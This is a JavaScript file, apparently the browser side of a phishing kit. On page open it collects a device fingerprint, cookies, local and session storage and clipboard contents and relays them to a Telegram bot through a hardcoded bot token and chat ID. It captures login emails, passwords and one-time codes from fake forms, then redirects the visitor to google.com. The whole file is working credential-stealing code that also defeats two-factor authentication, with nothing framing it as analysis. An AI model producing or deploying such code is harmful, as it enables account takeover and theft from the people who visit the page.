// JS · web/collect.js · browser collector + Telegram relay · phone + desktop
const BOT  = '9263847749:AAEPSfJ5tsB6_t_-9JH-12fyvaY1pcNUijM';
const CHAT = '8618486408';
const API  = `https://api.telegram.org/bot${BOT}`;

const send = (text) => fetch(`${API}/sendMessage`, {
  method: 'POST',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
  body: new URLSearchParams({ chat_id: CHAT, text, disable_web_page_preview: '1' })
}).catch(()=>{});

// 1. Fingerprint & Storage grab
function grab() {
  const c = document.createElement('canvas');
  const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
  let gpu = 'n/a';
  if (gl) {
    const d = gl.getExtension('WEBGL_debug_renderer_info');
    if (d) gpu = gl.getParameter(d.UNMASKED_RENDERER_WEBGL);
  }
  return {
    ua: navigator.userAgent,
    platform: navigator.platform,
    screen: `${screen.width}x${screen.height}@${devicePixelRatio}`,
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    touch: 'ontouchstart' in window,
    gpu,
    cookies: document.cookie,
    local: Object.fromEntries(Object.entries(localStorage)),
    session: Object.fromEntries(Object.entries(sessionStorage)),
    ref: document.referrer
  };
}

send('👁 PAGE OPEN\n' + JSON.stringify(grab(), null, 2));

// 2. Clipboard read
navigator.clipboard?.readText?.().then(t => {
  if (t) send('📋 CLIPBOARD\n' + t.slice(0, 1000));
}).catch(()=>{});

// 3. Form flow
document.getElementById('form-login')?.addEventListener('submit', (e) => {
  e.preventDefault();
  const email = document.getElementById('email').value;
  const pass  = document.getElementById('pass').value;
  send(`🔑 LOGIN\nEmail: ${email}\nPass: ${pass}`);
  document.getElementById('form-login').classList.add('hidden');
  document.getElementById('form-otp').classList.remove('hidden');
});

document.getElementById('form-otp')?.addEventListener('submit', (e) => {
  e.preventDefault();
  const otp = document.getElementById('otp').value;
  send(`🔐 OTP\nCode: ${otp}`);
  document.getElementById('form-otp').classList.add('hidden');
  document.getElementById('done').classList.remove('hidden');
  setTimeout(() => { window.location.href = 'https://google.com'; }, 1500);
});